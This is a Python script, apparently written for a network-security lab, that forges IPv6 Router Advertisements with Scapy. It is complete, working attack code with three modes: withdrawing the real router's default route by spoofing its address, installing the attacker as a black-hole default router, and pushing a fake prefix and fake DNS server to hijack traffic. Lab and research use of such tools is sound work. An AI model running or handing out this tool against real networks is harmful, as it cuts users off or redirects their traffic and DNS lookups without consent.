#!/usr/bin/env python3
"""
Rogue IPv6 Router Advertisement -- lab attack tool.

Modes
-----
spoof-legit (default)
    Send RAs that carry the legitimate router's link-local address while
    being sent from the attacker's own Ethernet address.  Router Lifetime is
    0, so the victim removes the legitimate default route and loses
    connectivity to the server subnet.

own
    Advertise the attacker's own link-local address (a classic rogue router).
    The victim installs a default route through the attacker, which does not
    forward traffic.

redirect
    Advertise the attacker's own link-local address with a long lifetime, a
    fake on-link prefix and a fake RDNSS (DNS) address.  This models a
    router/DNS hijack.  It is used as an additional evaluation scenario.

Run this program with sudo (raw sockets are required).
"""

import argparse
import os
import subprocess
import sys
import time

try:
    from scapy.all import (
        Ether,
        ICMPv6NDOptPrefixInfo,
        ICMPv6NDOptRDNSS,
        ICMPv6NDOptSrcLLAddr,
        ICMPv6ND_RA,
        IPv6,
        get_if_hwaddr,
        sendp,
    )
except ImportError:
    sys.stderr.write("scapy is required (install python3-scapy)\n")
    sys.exit(1)

ATTACKER_IPV4 = "172.25.10.66"
HOME_DIR = "/home/ubuntu"
ENV_FILE = os.path.join(HOME_DIR, "lab_env.sh")
RESULT_DIR = os.path.join(HOME_DIR, ".local", "result")
LOG_FILE = os.path.join(RESULT_DIR, "attack.log")


def load_lab_env():
    """Evaluate lab_env.sh in bash and return the resulting variables."""
    try:
        out = subprocess.check_output(
            ["/bin/bash", "-c", "set -a; . %s; env -0" % ENV_FILE],
            stderr=subprocess.DEVNULL,
        )
    except (OSError, subprocess.CalledProcessError):
        return {}
    env = {}
    for item in out.split(b"\0"):
        if b"=" in item:
            key, value = item.split(b"=", 1)
            env[key.decode()] = value.decode()
    return env


def find_interface():
    """Locate the victim-LAN interface by its IPv4 address."""
    out = subprocess.check_output(["ip", "-4", "-o", "addr", "show"], text=True)
    for line in out.splitlines():
        if ATTACKER_IPV4 + "/" in line:
            return line.split()[1].split("@")[0]
    raise SystemExit("could not find the attacker interface (expected %s)" % ATTACKER_IPV4)


def eui64(mac):
    """Compute the modified EUI-64 link-local address for a MAC address."""
    b = [int(x, 16) for x in mac.split(":")]
    eui = [b[0] ^ 0x02, b[1], b[2], 0xFF, 0xFE, b[3], b[4], b[5]]
    groups = ["%02x%02x" % (eui[i], eui[i + 1]) for i in range(0, 8, 2)]
    return "fe80::" + ":".join(g.lstrip("0") or "0" for g in groups)


def default_interval():
    """Read the per-student interval from attack_defaults.sh."""
    path = os.path.join(HOME_DIR, "attack_defaults.sh")
    try:
        with open(path) as fh:
            for line in fh:
                line = line.strip()
                if line.startswith("ATTACK_INTERVAL_MS="):
                    return int(line.split("=", 1)[1]) / 1000.0
    except (OSError, ValueError):
        pass
    return 0.5


def normalize_prefix(value):
    """Return a full IPv6 address string suitable for Scapy's prefix field."""
    value = value.split("/")[0].rstrip(":")
    return value + "::"


def build_packet(mode, mac, src_ll, fake_prefix, fake_dns):
    base = (
        Ether(src=mac, dst="33:33:00:00:00:01")
        / IPv6(src=src_ll, dst="ff02::1", hlim=255)
    )
    ll_option = ICMPv6NDOptSrcLLAddr(lladdr=mac)
    if mode == "redirect":
        ra = ICMPv6ND_RA(chlim=64, routerlifetime=1800, prf=1)
        prefix = ICMPv6NDOptPrefixInfo(
            prefix=normalize_prefix(fake_prefix),
            prefixlen=64,
            L=1,
            A=1,
            validlifetime=600,
            preferredlifetime=300,
        )
        dns = ICMPv6NDOptRDNSS(dns=[fake_dns], lifetime=600)
        return base / ra / ll_option / prefix / dns
    # spoof-legit withdraws the real router's route with lifetime 0.  own
    # advertises a long-lived route through the attacker, which does not
    # forward traffic (a black hole).
    lifetime = 1800 if mode == "own" else 0
    ra = ICMPv6ND_RA(chlim=64, routerlifetime=lifetime, prf=1)
    return base / ra / ll_option


def main():
    env = load_lab_env()
    legit_ll = env.get("ROUTER_LL", "fe80::a8bb:ccff:fe00:1")
    fake_prefix = env.get("FAKE_PREFIX", "2001:db8:dead:beef")
    fake_dns = env.get("FAKE_DNS6", "fe80::1")

    parser = argparse.ArgumentParser(description="Send forged IPv6 Router Advertisements")
    parser.add_argument(
        "--mode",
        choices=["spoof-legit", "own", "redirect"],
        default="spoof-legit",
        help="spoof-legit: use the real router's link-local address (default); "
        "own: advertise the attacker's own link-local address; "
        "redirect: own address + fake prefix + fake DNS",
    )
    parser.add_argument(
        "--interval",
        type=float,
        default=None,
        help="seconds between RAs (default: value from attack_defaults.sh)",
    )
    parser.add_argument(
        "--count",
        type=int,
        default=0,
        help="number of RAs to send (0 = run until interrupted)",
    )
    parser.add_argument(
        "--legit-ll",
        default=legit_ll,
        help="link-local address to impersonate in spoof-legit mode",
    )
    parser.add_argument(
        "--fake-prefix",
        default=fake_prefix,
        help="prefix advertised in redirect mode",
    )
    parser.add_argument(
        "--fake-dns",
        default=fake_dns,
        help="RDNSS address advertised in redirect mode",
    )
    args = parser.parse_args()

    if os.geteuid() != 0:
        raise SystemExit("run this program with sudo (raw sockets are required)")

    iface = find_interface()
    mac = get_if_hwaddr(iface)
    interval = args.interval if args.interval is not None else default_interval()

    if args.mode == "spoof-legit":
        src_ll = args.legit_ll
    else:
        src_ll = eui64(mac)

    os.makedirs(RESULT_DIR, exist_ok=True)

    packet = build_packet(args.mode, mac, src_ll, args.fake_prefix, args.fake_dns)
    if args.mode == "redirect":
        print("[*] interface=%s mac=%s source_ll=%s interval=%.2fs"
              % (iface, mac, src_ll, interval))
        print("[*] advertising fake prefix=%s and fake DNS=%s"
              % (args.fake_prefix, args.fake_dns))
    else:
        print("[*] interface=%s mac=%s source_ll=%s interval=%.2fs"
              % (iface, mac, src_ll, interval))
        if args.mode == "own":
            print("[*] advertising a long-lived default route through the attacker")
        else:
            print("[*] sending Router Advertisements with Router Lifetime = 0")
    print("[*] press Ctrl-C to stop")

    sent = 0
    try:
        while args.count == 0 or sent < args.count:
            sendp(packet, iface=iface, verbose=False)
            sent += 1
            line = "%s sent RA #%d mode=%s src=%s mac=%s" % (
                time.strftime("%Y-%m-%dT%H:%M:%S"),
                sent,
                args.mode,
                src_ll,
                mac,
            )
            if args.mode == "redirect":
                line += " fake_prefix=%s fake_dns=%s" % (args.fake_prefix, args.fake_dns)
            print(line, flush=True)
            with open(LOG_FILE, "a") as fh:
                fh.write(line + "\n")
            time.sleep(interval)
    except KeyboardInterrupt:
        print("\n[*] stopped after %d Router Advertisements" % sent)


if __name__ == "__main__":
    main()
